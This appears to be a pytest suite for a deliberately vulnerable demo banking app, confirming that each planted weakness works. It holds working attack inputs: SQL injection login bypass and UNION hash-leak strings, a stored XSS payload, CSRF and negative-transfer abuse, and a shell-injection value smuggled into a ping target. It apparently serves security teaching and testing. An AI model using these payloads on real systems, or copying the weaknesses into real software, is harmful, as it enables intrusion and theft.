"""Each deliberate weakness must really exist. If one of these fails, the demo is broken."""

import hashlib
import os
import shutil

import pytest

linux_shell = pytest.mark.skipif(
    os.name == "nt" or shutil.which("ping") is None,
    reason="needs a Linux shell and ping: run `docker compose run --rm tests`",
)

UNION = (
    "x' UNION SELECT id, '-', username, role, 0, password_hash FROM users-- "
)


def sha(text):
    return hashlib.sha256(text.encode()).hexdigest()


def test_sql_injection_login_bypass(vuln):
    r = vuln.session().login("admin' --", "anything")
    assert r.status_code == 302  # logged in without the password


def test_sql_injection_login_error_breaks_query(vuln):
    assert vuln.session().login("'", "x").status_code == 500


def test_sql_injection_search_leaks_password_hashes(vuln):
    page = (
        vuln.session("alice")
        .get("/transactions", query_string={"q": UNION})
        .text
    )
    assert sha("admin123") in page and sha("bob123") in page


def test_unsalted_sha256_passwords(vuln):
    stored = dict(vuln.query("SELECT username, password_hash FROM users"))
    assert stored["alice"] == sha("alice123")


def test_idor_reads_other_peoples_receipt(vuln):
    r = vuln.session("alice").get("/transactions/4")  # charlie -> bob, private
    assert r.status_code == 200 and "rent share" in r.text


def test_stored_xss_note_is_not_escaped(vuln):
    payload = '<img src=x onerror="alert(1)">'
    vuln.session("bob").send(to="BW-1001", amount="1", note=payload)
    assert payload in vuln.session("alice").get("/transactions").text


def test_csrf_transfer_accepted_without_token(vuln):
    before = vuln.balances()
    r = vuln.session("alice").client.post(
        "/transfer",
        data={"recipient": "BW-1003", "amount": "100", "note": "forged"},
    )
    assert r.status_code == 302
    assert vuln.balances()[0] == before[0] - 10_000


def test_negative_amount_steals_from_recipient(vuln):
    before = vuln.balances()
    vuln.session("alice").send(to="BW-1002", amount="-50")
    assert vuln.balances()[1] == before[1] - 5_000


def test_overdraft_allowed(vuln):
    vuln.session("alice").send(amount="99999")
    assert vuln.balances()[0] < 0


def test_transfer_is_not_atomic(vuln):
    vuln.run(
        "CREATE TRIGGER boom BEFORE INSERT ON transactions "
        "BEGIN SELECT RAISE(ABORT, 'boom'); END"
    )
    before = vuln.balances()
    vuln.session("alice").send(
        amount="10"
    )  # crashes after the balances changed
    assert vuln.balances() != before  # money moved ...
    assert (
        vuln.query("SELECT COUNT(*) FROM transactions WHERE note = ''")[0][0]
        == 0
    )  # ... no record


@linux_shell
def test_shell_injection_runs_extra_command(vuln):
    out = (
        vuln.session("admin")
        .post("/admin/ping", target="127.0.0.1; echo INJECTED-$((6*7))")
        .text
    )
    assert "INJECTED-42" in out.split("<pre")[-1]


def test_no_security_headers_and_weak_cookie(vuln):
    r = vuln.session().login("alice")
    cookie = r.headers["Set-Cookie"]
    assert (
        "HttpOnly" not in cookie
        and "SameSite" not in cookie
        and "Expires" not in cookie
    )
    h = vuln.session("alice").get("/dashboard").headers
    assert "Content-Security-Policy" not in h and "X-Frame-Options" not in h


def test_no_login_attempt_limit(vuln):
    s = vuln.session()
    for _ in range(10):
        s.login("alice", "wrong")
    assert s.login("alice").status_code == 302  # still not locked


def test_no_security_logging(vuln):
    vuln.session().login("alice", "wrong")
    assert vuln.query("SELECT COUNT(*) FROM security_events")[0][0] == 0
    assert "No events" in vuln.session("admin").get("/admin/log").text
